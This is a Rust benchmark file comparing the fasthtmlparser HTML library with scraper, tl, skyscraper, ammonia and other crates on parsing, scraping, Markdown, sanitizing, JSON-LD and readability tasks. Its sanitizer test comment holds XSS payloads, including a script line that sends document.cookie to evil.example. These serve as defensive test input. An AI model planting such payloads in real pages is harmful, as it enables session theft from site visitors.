//! Benchmarks of fasthtmlparser against scraper (html5ever + selectors), tl and skyscraper (XPath) on the same pages
//! as the .NET and Go benchmarks. Each library must extract the same records first. HTML → Markdown is compared with
//! htmd and html2md, Sanitize with ammonia (its default builder), JSON-LD with scraper or tl + serde_json on the
//! script blocks: the time and the memory allocated per page.
//!
//!     cd bench && cargo run --release
//!
//! With `--check` it only checks the records; with `--markdown`, `--sanitize` or `--jsonld` it runs only that
//! benchmark. `--readability` compares `Document::article()` with dom_smoothie and readability on the test pages of
//! Mozilla Readability: clone github.com/mozilla/readability and set FHP_READABILITY_PAGES to its test/test-pages.

use std::alloc::{GlobalAlloc, Layout, System};
use std::hint::black_box;
use std::sync::atomic::{AtomicUsize, Ordering::Relaxed};
use std::time::{Duration, Instant};

use fasthtmlparser::{
    by, decode_html, html_to_text, sanitize_html, CssQuery, Document, Tag, XPathQuery,
};

fn read(name: &str) -> String {
    std::fs::read_to_string(format!("{}/../testdata/{name}", env!("CARGO_MANIFEST_DIR"))).unwrap()
}

#[derive(Debug, PartialEq)]
struct Book {
    title: String,
    price: String,
    rating: String,
}

#[derive(Debug, PartialEq)]
struct Quote {
    text: String,
    author: String,
    tags: String,
}

fn last_word(s: &str) -> String {
    s.rsplit(' ').next().unwrap_or("").to_string()
}

// ----- fasthtmlparser -----

fn books_fast(page: &str) -> Vec<Book> {
    let doc = Document::parse(page);
    doc.find_all(by(Tag::ARTICLE).class("product_pod"))
        .into_iter()
        .map(|pod| Book {
            title: pod
                .find(by(Tag::H3))
                .and_then(|h| h.find(by(Tag::A)))
                .map(|a| a.attr("title").into_owned())
                .unwrap_or_default(),
            price: pod
                .find(by(Tag::P).class("price_color"))
                .map(|p| p.text().into_owned())
                .unwrap_or_default(),
            rating: pod
                .find(by(Tag::P).class("star-rating"))
                .map(|p| last_word(&p.attr("class")))
                .unwrap_or_default(),
        })
        .collect()
}

struct FastQueries {
    pods_css: CssQuery,
    title_css: CssQuery,
    price_css: CssQuery,
    rating_css: CssQuery,
    pods_xpath: XPathQuery,
    title_xpath: XPathQuery,
    price_xpath: XPathQuery,
    rating_xpath: XPathQuery,
    quote_css: CssQuery,
    text_css: CssQuery,
    author_css: CssQuery,
    tag_css: CssQuery,
}

const PODS_XPATH: &str = "//article[contains(concat(' ', @class, ' '), ' product_pod ')]";
const TITLE_XPATH: &str = ".//h3/a/@title";
const PRICE_XPATH: &str = ".//p[contains(concat(' ', @class, ' '), ' price_color ')]";
const RATING_XPATH: &str = ".//p[contains(concat(' ', @class, ' '), ' star-rating ')]/@class";

impl FastQueries {
    fn new() -> Self {
        let css = |s: &str| CssQuery::compile(s).unwrap();
        let xpath = |s: &str| XPathQuery::compile(s).unwrap();
        FastQueries {
            pods_css: css("article.product_pod"),
            title_css: css("h3 a"),
            price_css: css("p.price_color"),
            rating_css: css("p.star-rating"),
            pods_xpath: xpath(PODS_XPATH),
            title_xpath: xpath(TITLE_XPATH),
            price_xpath: xpath(PRICE_XPATH),
            rating_xpath: xpath(RATING_XPATH),
            quote_css: css("div.quote"),
            text_css: css("span.text"),
            author_css: css("small.author"),
            tag_css: css("a.tag"),
        }
    }
}

fn books_fast_css(q: &FastQueries, page: &str) -> Vec<Book> {
    let doc = Document::parse(page);
    q.pods_css
        .all(&doc)
        .into_iter()
        .map(|pod| Book {
            title: q
                .title_css
                .first_in(pod)
                .map(|a| a.attr("title").into_owned())
                .unwrap_or_default(),
            price: q
                .price_css
                .first_in(pod)
                .map(|p| p.text().into_owned())
                .unwrap_or_default(),
            rating: q
                .rating_css
                .first_in(pod)
                .map(|p| last_word(&p.attr("class")))
                .unwrap_or_default(),
        })
        .collect()
}

fn books_fast_xpath(q: &FastQueries, page: &str) -> Vec<Book> {
    let doc = Document::parse(page);
    q.pods_xpath
        .nodes(&doc)
        .into_iter()
        .map(|pod| Book {
            title: q.title_xpath.value_from(pod).unwrap_or_default(),
            price: q.price_xpath.value_from(pod).unwrap_or_default(),
            rating: last_word(&q.rating_xpath.value_from(pod).unwrap_or_default()),
        })
        .collect()
}

fn quotes_fast(page: &str) -> Vec<Quote> {
    let doc = Document::parse(page);
    doc.find_all(by(Tag::DIV).class("quote"))
        .into_iter()
        .map(|q| Quote {
            text: q
                .find(by(Tag::SPAN).class("text"))
                .map(|n| n.text().into_owned())
                .unwrap_or_default(),
            author: q
                .find(by(Tag::SMALL).class("author"))
                .map(|n| n.text().into_owned())
                .unwrap_or_default(),
            tags: q
                .find_all(by(Tag::A).class("tag"))
                .iter()
                .map(|a| a.text())
                .collect::<Vec<_>>()
                .join(","),
        })
        .collect()
}

fn quotes_fast_css(fq: &FastQueries, page: &str) -> Vec<Quote> {
    let doc = Document::parse(page);
    fq.quote_css
        .all(&doc)
        .into_iter()
        .map(|q| Quote {
            text: fq
                .text_css
                .first_in(q)
                .map(|n| n.text().into_owned())
                .unwrap_or_default(),
            author: fq
                .author_css
                .first_in(q)
                .map(|n| n.text().into_owned())
                .unwrap_or_default(),
            tags: fq
                .tag_css
                .all_in(q)
                .iter()
                .map(|a| a.text())
                .collect::<Vec<_>>()
                .join(","),
        })
        .collect()
}

// ----- scraper (html5ever + selectors) -----

struct ScraperQueries {
    pods: scraper::Selector,
    title: scraper::Selector,
    price: scraper::Selector,
    rating: scraper::Selector,
    quote: scraper::Selector,
    text: scraper::Selector,
    author: scraper::Selector,
    tag: scraper::Selector,
}

impl ScraperQueries {
    fn new() -> Self {
        let s = |s: &str| scraper::Selector::parse(s).unwrap();
        ScraperQueries {
            pods: s("article.product_pod"),
            title: s("h3 a"),
            price: s("p.price_color"),
            rating: s("p.star-rating"),
            quote: s("div.quote"),
            text: s("span.text"),
            author: s("small.author"),
            tag: s("a.tag"),
        }
    }
}

fn scraper_text(e: scraper::ElementRef) -> String {
    e.text().collect::<String>().trim().to_string()
}

fn books_scraper(q: &ScraperQueries, page: &str) -> Vec<Book> {
    let doc = scraper::Html::parse_document(page);
    doc.select(&q.pods)
        .map(|pod| Book {
            title: pod
                .select(&q.title)
                .next()
                .and_then(|a| a.attr("title"))
                .unwrap_or("")
                .to_string(),
            price: pod
                .select(&q.price)
                .next()
                .map(scraper_text)
                .unwrap_or_default(),
            rating: pod
                .select(&q.rating)
                .next()
                .and_then(|p| p.attr("class"))
                .map(last_word)
                .unwrap_or_default(),
        })
        .collect()
}

fn quotes_scraper(sq: &ScraperQueries, page: &str) -> Vec<Quote> {
    let doc = scraper::Html::parse_document(page);
    doc.select(&sq.quote)
        .map(|q| Quote {
            text: q
                .select(&sq.text)
                .next()
                .map(scraper_text)
                .unwrap_or_default(),
            author: q
                .select(&sq.author)
                .next()
                .map(scraper_text)
                .unwrap_or_default(),
            tags: q
                .select(&sq.tag)
                .map(scraper_text)
                .collect::<Vec<_>>()
                .join(","),
        })
        .collect()
}

// ----- tl -----

fn books_tl(page: &str) -> Vec<Book> {
    let dom = tl::parse(page, tl::ParserOptions::default()).unwrap();
    let parser = dom.parser();
    let first = |tag: &tl::HTMLTag, selector: &str| {
        tag.query_selector(parser, selector)
            .and_then(|mut it| it.next())
            .and_then(|h| h.get(parser))
            .and_then(|n| n.as_tag())
            .cloned()
    };
    let attr = |tag: Option<tl::HTMLTag>, name: &str| {
        // tl does not decode character references (&#39;): a scraper has to
        tag.and_then(|t| {
            t.attributes()
                .get(name)
                .flatten()
                .map(|b| decode_html(&b.as_utf8_str()).into_owned())
        })
        .unwrap_or_default()
    };
    dom.query_selector("article.product_pod")
        .unwrap()
        .filter_map(|h| h.get(parser).and_then(|n| n.as_tag()))
        .map(|pod| Book {
            // tl has no descendant combinator: "h3 a" finds nothing
            title: attr(first(pod, "h3").and_then(|h3| first(&h3, "a")), "title"),
            price: first(pod, "p.price_color")
                .map(|p| p.inner_text(parser).trim().to_string())
                .unwrap_or_default(),
            rating: last_word(&attr(first(pod, "p.star-rating"), "class")),
        })
        .collect()
}

// ----- skyscraper (XPath) -----

fn books_skyscraper(xpaths: &[skyscraper::xpath::Xpath; 4], page: &str) -> Vec<Book> {
    use skyscraper::xpath::XpathItemTree;
    let document = skyscraper::html::parse(page).unwrap();
    let tree: &XpathItemTree = &document; // html::parse gives the XPath tree
    let pods = xpaths[0].apply(tree).unwrap();
    let mut result = Vec::new();
    for pod in pods.into_iter() {
        let value = |x: &skyscraper::xpath::Xpath| -> String {
            let set = x.apply_to_item(tree, pod.clone()).unwrap();
            match set.into_iter().next() {
                None => String::new(),
                Some(item) => {
                    let node = item.as_node().unwrap();
                    if let Ok(a) = node.as_attribute_node() {
                        a.value.clone()
                    } else {
                        node.text_content(tree).trim().to_string()
                    }
                }
            }
        };
        result.push(Book {
            title: value(&xpaths[1]),
            price: value(&xpaths[2]),
            rating: last_word(&value(&xpaths[3])),
        });
    }
    result
}

// ----- memory: what a call allocates in all, and the most it holds at once -----

struct Counting;

static ALLOCATED: AtomicUsize = AtomicUsize::new(0);
static LIVE: AtomicUsize = AtomicUsize::new(0);
static PEAK: AtomicUsize = AtomicUsize::new(0);

unsafe impl GlobalAlloc for Counting {
    unsafe fn alloc(&self, layout: Layout) -> *mut u8 {
        ALLOCATED.fetch_add(layout.size(), Relaxed);
        let live = LIVE.fetch_add(layout.size(), Relaxed) + layout.size();
        PEAK.fetch_max(live, Relaxed);
        unsafe { System.alloc(layout) }
    }

    unsafe fn dealloc(&self, ptr: *mut u8, layout: Layout) {
        LIVE.fetch_sub(layout.size(), Relaxed);
        unsafe { System.dealloc(ptr, layout) }
    }

    unsafe fn realloc(&self, ptr: *mut u8, layout: Layout, new_size: usize) -> *mut u8 {
        if new_size > layout.size() {
            ALLOCATED.fetch_add(new_size - layout.size(), Relaxed);
            let live = LIVE.fetch_add(new_size - layout.size(), Relaxed) + new_size - layout.size();
            PEAK.fetch_max(live, Relaxed);
        } else {
            LIVE.fetch_sub(layout.size() - new_size, Relaxed);
        }
        unsafe { System.realloc(ptr, layout, new_size) }
    }
}

#[global_allocator]
static GLOBAL: Counting = Counting;

/// The bytes one call allocates in all (reallocations count what they add), and the most it holds at once.
fn memory(f: &mut dyn FnMut()) -> (usize, usize) {
    let live = LIVE.load(Relaxed);
    PEAK.store(live, Relaxed);
    let before = ALLOCATED.load(Relaxed);
    f();
    (ALLOCATED.load(Relaxed) - before, PEAK.load(Relaxed) - live)
}

fn markdown_fast(page: &str) -> String {
    Document::parse(page).markdown()
}

fn markdown_htmd(page: &str) -> String {
    htmd::convert(page).unwrap()
}

fn markdown_html2md(page: &str) -> String {
    html2md::parse_html(page)
}

fn markdown_row(task: &str, lib: &str, bytes: usize, f: &mut dyn FnMut()) {
    let t = measure(f);
    let (allocated, peak) = memory(f);
    println!(
        "| {task} | {lib} | {:.1} µs | {:.0} MB/s | {} KB | {} KB |",
        t.as_secs_f64() * 1e6,
        bytes as f64 / t.as_secs_f64() / 1e6,
        allocated / 1024,
        peak / 1024
    );
}

fn markdown_bench(pages: &[(&str, &String)]) {
    println!("| HTML → Markdown | library | time | throughput | allocated | peak |\n|---|---|---:|---:|---:|---:|");
    for &(name, page) in pages {
        let n = page.len();
        markdown_row(name, "fasthtmlparser (parse + markdown)", n, &mut || {
            black_box(markdown_fast(black_box(page)));
        });
        markdown_row(name, "htmd", n, &mut || {
            black_box(markdown_htmd(black_box(page)));
        });
        markdown_row(name, "html2md", n, &mut || {
            black_box(markdown_html2md(black_box(page)));
        });
    }
    println!();
}

// ----- Sanitize -----

/// A user comment of 1 KB with the usual tricks in it (the same as in the .NET SanitizeBenchmarks).
const COMMENT: &str = concat!(
    "<p>Great post! I <b>really</b> liked the part about <a href=\"https://example.com/foxes\" onclick=\"track()\">foxes</a>.</p>",
    "<p style=\"color: red; background: url(javascript:alert(1))\">Here is my <i>own</i> list:</p>",
    "<ul><li>first <img src=\"x\" onerror=\"alert(1)\"></li><li>second <a href=\"javascript:alert(2)\">click</a></li>",
    "<li>third <script>document.location='https://evil.example/?c='+document.cookie</script></li></ul>",
    "<blockquote>Quote from the article: <q>foxes are quick</q> &amp; dogs are lazy &lt;3</blockquote>",
    "<svg><style><img src=x onerror=alert(3)></style></svg><iframe src=\"https://evil.example\"></iframe>",
    "<p>Thanks, <span class=\"sig\" data-user=\"42\">Jane</span><br>PS: <code>&lt;b&gt;</code> is bold.</p>",
    "<table><tr><th>Name</th><th>Score</th></tr><tr><td>Fox</td><td>10</td></tr></table><!-- end -->",
);

fn sanitize_ammonia(page: &str) -> String {
    ammonia::clean(page)
}

fn sanitize_bench(pages: &[(&str, &str)]) {
    println!("| Sanitize | library | time | throughput | allocated | peak |\n|---|---|---:|---:|---:|---:|");
    for &(name, page) in pages {
        // both have to keep the text of the page
        let ours = html_to_text(&sanitize_html(page)).chars().count();
        let theirs = html_to_text(&sanitize_ammonia(page)).chars().count();
        assert!(
            ours > 0 && theirs > 0 && ours >= theirs / 2 && theirs >= ours / 2,
            "{name}: {ours} vs {theirs}"
        );

        let n = page.len();
        markdown_row(name, "fasthtmlparser (parse + sanitize)", n, &mut || {
            black_box(sanitize_html(black_box(page)));
        });
        markdown_row(name, "ammonia (default)", n, &mut || {
            black_box(sanitize_ammonia(black_box(page)));
        });
    }
    println!();
}

// ----- JSON-LD -----

/// The block of the .NET benchmark (JsonLdBenchmarks.cs): a product on the books page.
const PRODUCT_BLOCK: &str = r#"{"@context":"https://schema.org","@type":"Product","name":"A Light in the Attic","offers":{"@type":"Offer","price":"51.77","priceCurrency":"GBP"}}"#;

/// A shop page as Yoast and the shops write it: a graph of a web page, its breadcrumbs, the site, the organization
/// and a product with offers and images, and a second block with the breadcrumbs again.
const SHOP_BLOCKS: &str = r#"<script type="application/ld+json">
{"@context":"https://schema.org","@graph":[
 {"@type":"WebPage","@id":"https://shop.example.com/p/iphone-16/#webpage","url":"https://shop.example.com/p/iphone-16/","name":"Apple iPhone 16 128GB Black – Example Shop","isPartOf":{"@id":"https://shop.example.com/#website"},"primaryImageOfPage":{"@id":"https://shop.example.com/p/iphone-16/#primaryimage"},"datePublished":"2026-09-20T08:00:00+00:00","dateModified":"2026-12-01T10:30:00+00:00","breadcrumb":{"@id":"https://shop.example.com/p/iphone-16/#breadcrumb"},"inLanguage":"en-US"},
 {"@type":"ImageObject","@id":"https://shop.example.com/p/iphone-16/#primaryimage","url":"https://shop.example.com/img/iphone-16-black.jpg","contentUrl":"https://shop.example.com/img/iphone-16-black.jpg","width":1200,"height":1200},
 {"@type":"BreadcrumbList","@id":"https://shop.example.com/p/iphone-16/#breadcrumb","itemListElement":[{"@type":"ListItem","position":1,"name":"Home","item":"https://shop.example.com/"},{"@type":"ListItem","position":2,"name":"Phones","item":"https://shop.example.com/c/phones/"},{"@type":"ListItem","position":3,"name":"Apple iPhone 16 128GB Black"}]},
 {"@type":"WebSite","@id":"https://shop.example.com/#website","url":"https://shop.example.com/","name":"Example Shop","publisher":{"@id":"https://shop.example.com/#organization"},"potentialAction":[{"@type":"SearchAction","target":{"@type":"EntryPoint","urlTemplate":"https://shop.example.com/?s={search_term_string}"},"query-input":"required name=search_term_string"}]},
 {"@type":"Organization","@id":"https://shop.example.com/#organization","name":"Example Shop Ltd.","url":"https://shop.example.com/","logo":{"@type":"ImageObject","url":"https://shop.example.com/logo.png","width":512,"height":512},"sameAs":["https://www.facebook.com/exampleshop","https://x.com/exampleshop"]},
 {"@type":"Product","@id":"https://shop.example.com/p/iphone-16/#product","name":"Apple iPhone 16 128GB Black","sku":"30074323","gtin13":"0195949822537","brand":{"@type":"Brand","name":"Apple"},"description":"6.1-inch Super Retina XDR display, A18 chip, 48MP Fusion camera.","image":["https://shop.example.com/img/iphone-16-black.jpg","https://shop.example.com/img/iphone-16-black-2.jpg","https://shop.example.com/img/iphone-16-black-3.jpg"],
  "aggregateRating":{"@type":"AggregateRating","ratingValue":"4.8","reviewCount":"1287"},
  "offers":[{"@type":"Offer","url":"https://shop.example.com/p/iphone-16/","price":"799.00","priceCurrency":"USD","availability":"https://schema.org/InStock","itemCondition":"https://schema.org/NewCondition","seller":{"@id":"https://shop.example.com/#organization"},"priceValidUntil":"2027-12-31"},
            {"@type":"Offer","url":"https://shop.example.com/p/iphone-16/?refurbished","price":"649.00","priceCurrency":"USD","availability":"https://schema.org/LimitedAvailability","itemCondition":"https://schema.org/RefurbishedCondition"}],
  "mainEntityOfPage":{"@id":"https://shop.example.com/p/iphone-16/#webpage"}}]}
</script>
<script type="application/ld+json">{"@context":"https://schema.org","@type":"BreadcrumbList","itemListElement":[{"@type":"ListItem","position":1,"name":"Home","item":"https://shop.example.com/"},{"@type":"ListItem","position":2,"name":"Phones","item":"https://shop.example.com/c/phones/"}]}</script>
"#;

const JSONLD_URL: &str = "https://example.com/p/1";

/// What a scraper does with the block: trimmed, CDATA taken off, no other repairs, no items out of "@graph".
fn json_of(text: &str) -> serde_json::Value {
    let mut t = text.trim();
    t = t.strip_prefix("<![CDATA[").unwrap_or(t);
    t = t.strip_suffix("]]>").unwrap_or(t);
    serde_json::from_str(t).unwrap()
}

fn jsonld_fast(page: &str) -> usize {
    Document::parse_with_url(page, JSONLD_URL).json_ld().len()
}

fn jsonld_scraper(selector: &scraper::Selector, page: &str) -> Vec<serde_json::Value> {
    let doc = scraper::Html::parse_document(page);
    doc.select(selector)
        .map(|s| json_of(&s.text().collect::<String>()))
        .collect()
}

fn jsonld_tl(page: &str) -> Vec<serde_json::Value> {
    let dom = tl::parse(page, tl::ParserOptions::default()).unwrap();
    let parser = dom.parser();
    dom.query_selector("script[type='application/ld+json']")
        .unwrap()
        .filter_map(|h| h.get(parser))
        .map(|n| json_of(&n.inner_text(parser)))
        .collect()
}

fn jsonld_bench(pages: &[(&str, &str)]) {
    println!("| JSON-LD | library | time | throughput | allocated | peak |\n|---|---|---:|---:|---:|---:|");
    let selector = scraper::Selector::parse("script[type='application/ld+json']").unwrap();
    for &(name, page) in pages {
        // all have to read the same blocks: an error is not a faster result
        let data = Document::parse_with_url(page, JSONLD_URL).json_ld();
        let mut positions: Vec<usize> = data.items().iter().map(|i| i.position()).collect();
        positions.dedup();
        let blocks = positions.len();
        assert!(data.errors().is_empty() && blocks > 0, "{name}");
        assert_eq!(jsonld_scraper(&selector, page).len(), blocks, "{name}");
        assert_eq!(jsonld_tl(page).len(), blocks, "{name}");

        let n = page.len();
        markdown_row(name, "fasthtmlparser (parse only)", n, &mut || {
            black_box(Document::parse_with_url(black_box(page), JSONLD_URL));
        });
        markdown_row(name, "fasthtmlparser (parse + json_ld)", n, &mut || {
            black_box(jsonld_fast(black_box(page)));
        });
        markdown_row(name, "scraper + serde_json", n, &mut || {
            black_box(jsonld_scraper(&selector, black_box(page)));
        });
        markdown_row(name, "tl + serde_json", n, &mut || {
            black_box(jsonld_tl(black_box(page)));
        });
    }
    println!();
}

// ----- Article (Readability) -----

const ARTICLE_URL: &str = "http://fakehost/test/page.html";

fn article_fast(page: &str) -> usize {
    Document::parse_with_url(page, ARTICLE_URL)
        .article()
        .map_or(0, |a| a.text_content().len())
}

fn article_dom_smoothie(page: &str) -> usize {
    dom_smoothie::Readability::new(page, Some(ARTICLE_URL), None)
        .and_then(|mut r| r.parse())
        .map_or(0, |a| a.text_content.len())
}

fn article_readability(page: &str, url: &url::Url) -> usize {
    readability::extractor::extract(&mut page.as_bytes(), url).map_or(0, |a| a.text.len())
}

fn readability_bench() {
    let Some(dir) = std::env::var_os("FHP_READABILITY_PAGES") else {
        eprintln!("set FHP_READABILITY_PAGES to the test/test-pages folder of github.com/mozilla/readability");
        return;
    };
    let mut names: Vec<_> = std::fs::read_dir(&dir)
        .unwrap()
        .map(|e| e.unwrap().path())
        .filter(|p| p.join("source.html").exists())
        .collect();
    names.sort();
    let pages: Vec<(String, String)> = names
        .iter()
        .map(|p| {
            let name = p.file_name().unwrap().to_string_lossy().into_owned();
            (name, std::fs::read_to_string(p.join("source.html")).unwrap())
        })
        .collect();
    let url = url::Url::parse(ARTICLE_URL).unwrap();
    let total: usize = pages.iter().map(|(_, p)| p.len()).sum();

    // every library finds an article on the pages measured one by one
    let single = ["ars-1", "medium-1", "wikipedia", "nytimes-1"];
    for name in single {
        let page = &pages.iter().find(|(n, _)| n == name).unwrap().1;
        assert!(article_fast(page) > 500, "{name}");
        assert!(article_dom_smoothie(page) > 500, "{name}");
        assert!(article_readability(page, &url) > 500, "{name}");
    }

    println!("| Article (parse + extract) | library | time | throughput | allocated | peak |\n|---|---|---:|---:|---:|---:|");
    for name in single {
        let page = &pages.iter().find(|(n, _)| n == name).unwrap().1;
        let task = format!("{name} {} KB", page.len() / 1024);
        let n = page.len();
        markdown_row(&task, "fasthtmlparser", n, &mut || {
            black_box(article_fast(black_box(page)));
        });
        markdown_row(&task, "dom_smoothie", n, &mut || {
            black_box(article_dom_smoothie(black_box(page)));
        });
        markdown_row(&task, "readability", n, &mut || {
            black_box(article_readability(black_box(page), &url));
        });
    }
    let task = format!("all {} pages, {} KB", pages.len(), total / 1024);
    markdown_row(&task, "fasthtmlparser", total, &mut || {
        for (_, p) in &pages {
            black_box(article_fast(black_box(p)));
        }
    });
    markdown_row(&task, "dom_smoothie", total, &mut || {
        for (_, p) in &pages {
            black_box(article_dom_smoothie(black_box(p)));
        }
    });
    markdown_row(&task, "readability", total, &mut || {
        for (_, p) in &pages {
            black_box(article_readability(black_box(p), &url));
        }
    });
    markdown_row(&task, "fasthtmlparser is_probably_readable", total, &mut || {
        for (_, p) in &pages {
            black_box(Document::parse(black_box(p.as_str())).is_probably_readable());
        }
    });
    println!();
}

// ----- timing -----

/// The median time per call of five batches.
fn measure(f: &mut dyn FnMut()) -> Duration {
    let mut iterations = 1u32;
    loop {
        let start = Instant::now();
        for _ in 0..iterations {
            f();
        }
        if start.elapsed() > Duration::from_millis(100) {
            break;
        }
        iterations *= 2;
    }
    let mut samples: Vec<Duration> = (0..5)
        .map(|_| {
            let start = Instant::now();
            for _ in 0..iterations * 5 {
                f();
            }
            start.elapsed() / (iterations * 5)
        })
        .collect();
    samples.sort();
    samples[2]
}

fn row(task: &str, lib: &str, bytes: usize, f: &mut dyn FnMut()) {
    let t = measure(f);
    let mbs = if bytes > 0 {
        format!("{:.0} MB/s", bytes as f64 / t.as_secs_f64() / 1e6)
    } else {
        String::new()
    };
    println!(
        "| {task} | {lib} | {:.1} µs | {mbs} |",
        t.as_secs_f64() * 1e6
    );
}

fn main() {
    let quotes = read("quotes/page1.html");
    let laptops = read("webscraper/laptops.html");
    let books = read("books/index.html");
    let books_x10 = books.repeat(10);
    let books_no_end = books.replace("</li>", "").replace("</p>", "");

    let fq = FastQueries::new();
    let sq = ScraperQueries::new();
    let xq = [PODS_XPATH, TITLE_XPATH, PRICE_XPATH, RATING_XPATH]
        .map(|x| skyscraper::xpath::parse(x).unwrap());

    // every library must extract the same records
    let expected = books_fast(&books);
    assert_eq!(expected.len(), 20);
    assert_eq!(books_fast_css(&fq, &books), expected);
    assert_eq!(books_fast_xpath(&fq, &books), expected);
    assert_eq!(books_scraper(&sq, &books), expected);
    assert_eq!(books_tl(&books), expected);
    assert_eq!(books_skyscraper(&xq, &books), expected);
    let expected_quotes = quotes_fast(&quotes);
    assert_eq!(expected_quotes.len(), 10);
    assert_eq!(quotes_fast_css(&fq, &quotes), expected_quotes);
    assert_eq!(quotes_scraper(&sq, &quotes), expected_quotes);
    println!("{:?}\n{}\n", expected[0], expected_quotes[0].author);

    // every converter gives the titles of the books
    for markdown in [
        markdown_fast(&books),
        markdown_htmd(&books),
        markdown_html2md(&books),
    ] {
        assert!(markdown.contains("A Light in the ..."), "{markdown}");
    }
    // both sanitizers keep the text of the page and drop the script of the comment
    for safe in [sanitize_html(&books), sanitize_ammonia(&books)] {
        assert!(html_to_text(&safe).contains("A Light in the ..."), "{safe}");
    }
    for safe in [sanitize_html(COMMENT), sanitize_ammonia(COMMENT)] {
        assert!(
            !safe.contains("script") && !safe.contains("onerror") && safe.contains("Jane"),
            "{safe}"
        );
    }
    if std::env::args().any(|a| a == "--check") {
        return; // CI: the records only
    }
    if std::env::args().any(|a| a == "--readability") {
        readability_bench();
        return;
    }

    let markdown_pages = [
        ("quotes 11 KB", &quotes),
        ("laptops 38 KB", &laptops),
        ("books 51 KB", &books),
        ("books x10 510 KB", &books_x10),
    ];
    if std::env::args().any(|a| a == "--markdown") {
        markdown_bench(&markdown_pages);
        return;
    }
    let sanitize_pages = [
        ("comment 1 KB", COMMENT),
        ("quotes 11 KB", quotes.as_str()),
        ("laptops 38 KB", laptops.as_str()),
        ("books 51 KB", books.as_str()),
        ("books x10 510 KB", books_x10.as_str()),
    ];
    if std::env::args().any(|a| a == "--sanitize") {
        sanitize_bench(&sanitize_pages);
        return;
    }
    let books_product = books.replace(
        "</head>",
        &format!("<script type=\"application/ld+json\">{PRODUCT_BLOCK}</script></head>"),
    );
    let books_shop = books.replace("</head>", &format!("{SHOP_BLOCKS}</head>"));
    let jsonld_pages = [
        ("books 51 KB + product block", books_product.as_str()),
        ("books 55 KB + shop graph (2 blocks)", books_shop.as_str()),
    ];
    if std::env::args().any(|a| a == "--jsonld") {
        jsonld_bench(&jsonld_pages);
        return;
    }

    println!("| task | library | time | throughput |\n|---|---|---:|---:|");
    for (name, page) in [
        ("parse quotes 11 KB", &quotes),
        ("parse laptops 38 KB", &laptops),
        ("parse books 51 KB", &books),
        ("parse books x10 510 KB", &books_x10),
        ("parse books, no </li> </p>", &books_no_end),
    ] {
        let n = page.len();
        row(name, "fasthtmlparser", n, &mut || {
            black_box(Document::parse(black_box(page.as_str())));
        });
        row(name, "scraper (html5ever)", n, &mut || {
            black_box(scraper::Html::parse_document(black_box(page)));
        });
        row(name, "tl", n, &mut || {
            black_box(tl::parse(black_box(page), tl::ParserOptions::default()).unwrap());
        });
        row(name, "skyscraper", n, &mut || {
            black_box(skyscraper::html::parse(black_box(page)).unwrap());
        });
    }

    row("scrape 20 books", "fasthtmlparser find", 0, &mut || {
        black_box(books_fast(black_box(&books)));
    });
    row("scrape 20 books", "fasthtmlparser CSS", 0, &mut || {
        black_box(books_fast_css(&fq, black_box(&books)));
    });
    row("scrape 20 books", "fasthtmlparser XPath", 0, &mut || {
        black_box(books_fast_xpath(&fq, black_box(&books)));
    });
    row("scrape 20 books", "scraper CSS", 0, &mut || {
        black_box(books_scraper(&sq, black_box(&books)));
    });
    row("scrape 20 books", "tl CSS", 0, &mut || {
        black_box(books_tl(black_box(&books)));
    });
    row("scrape 20 books", "skyscraper XPath", 0, &mut || {
        black_box(books_skyscraper(&xq, black_box(&books)));
    });
    row("scrape 10 quotes", "fasthtmlparser find", 0, &mut || {
        black_box(quotes_fast(black_box(&quotes)));
    });
    row("scrape 10 quotes", "fasthtmlparser CSS", 0, &mut || {
        black_box(quotes_fast_css(&fq, black_box(&quotes)));
    });
    row("scrape 10 quotes", "scraper CSS", 0, &mut || {
        black_box(quotes_scraper(&sq, black_box(&quotes)));
    });
    println!();

    markdown_bench(&markdown_pages);
    sanitize_bench(&sanitize_pages);
    jsonld_bench(&jsonld_pages);
}
